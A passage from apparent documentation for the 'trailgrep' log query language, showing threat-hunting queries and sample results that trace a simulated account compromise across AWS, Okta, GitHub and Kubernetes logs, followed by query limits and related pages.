2026-12-20T09:01:48Z  aws:cloudtrail   ConsoleLogin                      failure            203.0.113.50
2026-12-20T09:02:30Z  crowdstrike:fdr  ProcessRollup2                    null               null
2026-12-20T09:02:41Z  crowdstrike:fdr  ProcessRollup2                    null               null
2026-12-20T09:02:55Z  crowdstrike:fdr  ProcessRollup2                    null               null
2026-12-20T09:03:05Z  aws:cloudtrail   ConsoleLogin                      success            203.0.113.50
2026-12-20T09:05:30Z  aws:cloudtrail   CreateAccessKey                   success            203.0.113.50
```

### Threat-list addresses in every source

```trailgrep
ecs.source.ip in lookuptable("threat_ips")
| stats count() as events, values(ecs.user.name) as who by _type, ecs.source.ip
```

```result
_type           ecs.source.ip  events  who
aws:cloudtrail  203.0.113.50   10      ["bob", "svc-backup"]
aws:vpcflow     203.0.113.80   3       null
github:audit    203.0.113.50   6       ["bob", "mallory"]
k8s:audit       203.0.113.50   4       ["bob@example.com"]
k8s:audit       203.0.113.80   1       ["system:anonymous"]
nginx:access    203.0.113.80   3       null
okta:system     203.0.113.50   5       ["bob"]
```

### What an attacker did after getting in

The subquery finds the addresses with three or more failed AWS sign-ins. The outer query
lists everything that succeeded from those addresses, in every source.

```trailgrep
let attackers = {{ _index=cloudtrail eventName=ConsoleLogin
  responseElements.ConsoleLogin=Failure
  | stats count() as failures by sourceIPAddress
  | where failures >= 3 }};
ecs.source.ip in $attackers ecs.event.outcome=success
| stats count() as events, values(ecs.event.action) as actions by _type, ecs.user.name
```

```result
_type           ecs.user.name    events  actions
aws:cloudtrail  bob              5       ["AttachUserPolicy", "ConsoleLogin", "CreateAccessKey", "PutBucketPolicy", "StopLogging"]
aws:cloudtrail  svc-backup       2       ["GetObject"]
github:audit    bob              3       ["org.add_member", "protected_branch.destroy", "repo.access"]
github:audit    mallory          3       ["git.clone", "personal_access_token.access_granted"]
k8s:audit       bob@example.com  4       ["create", "get", "list"]
okta:system     bob              2       ["user.mfa.factor.deactivate", "user.session.start"]
```

### AWS sign-ins from an address that failed in Okta

The join carries the Okta failures over to the AWS sign-in from the same address.

```trailgrep
_index=cloudtrail eventName=ConsoleLogin responseElements.ConsoleLogin=Success
| join type=inner {{ _index=okta eventType=user.session.start outcome.result=FAILURE
    | stats count() as okta_failures, latest() as last_okta_failure
      by client.ipAddress }} on sourceIPAddress = client.ipAddress
| table _time, userIdentity.userName, sourceIPAddress, okta_failures, last_okta_failure
```

```result
_time                 userIdentity.userName  sourceIPAddress  okta_failures  last_okta_failure
2026-12-20T09:03:05Z  bob                    203.0.113.50     2              2026-12-20T08:58:40Z
```

### AWS callers who never signed in through Okta

People reach AWS through Okta. A caller with no Okta sign-in is a service, the root
account or a key used directly.

```trailgrep
_index=cloudtrail not ecs.user.name in {{ _index=okta eventType=user.session.start
  outcome.result=SUCCESS | stats count() by ecs.user.name }}
| stats count() as calls, values(userIdentity.type) as kind by ecs.user.name
```

```result
ecs.user.name  calls  kind
deploy_bot     4      ["AssumedRole"]
root           1      ["Root"]
svc-backup     2      ["IAMUser"]
```

## Limits

- A query that groups, sorts or computes after the filter reads the matching events. It
  stops at the scan limit, 200,000 events by default, and marks the result as partial.
  See [Performance](performance.md).
- A subquery returns at most 100,000 rows, and a list from a subquery or a lookup table
  holds at most 10,000 values. See [Joins, subqueries and let](joins.md).
- `values()` keeps at most 100 values for each group.
- The results on this page come from the example data set. Queries were not run against
  real AWS, Okta, GitHub, Kubernetes or endpoint tenants.

## Related pages

- [Query language](index.md) teaches the parts these queries are made of.
- [Indexes and built-in indexes](indexes.md) has ready queries for `_audit`, `_usage` and
  `_detections`.
- [Cheat sheet](cheat-sheet.md) lists the syntax on one page.
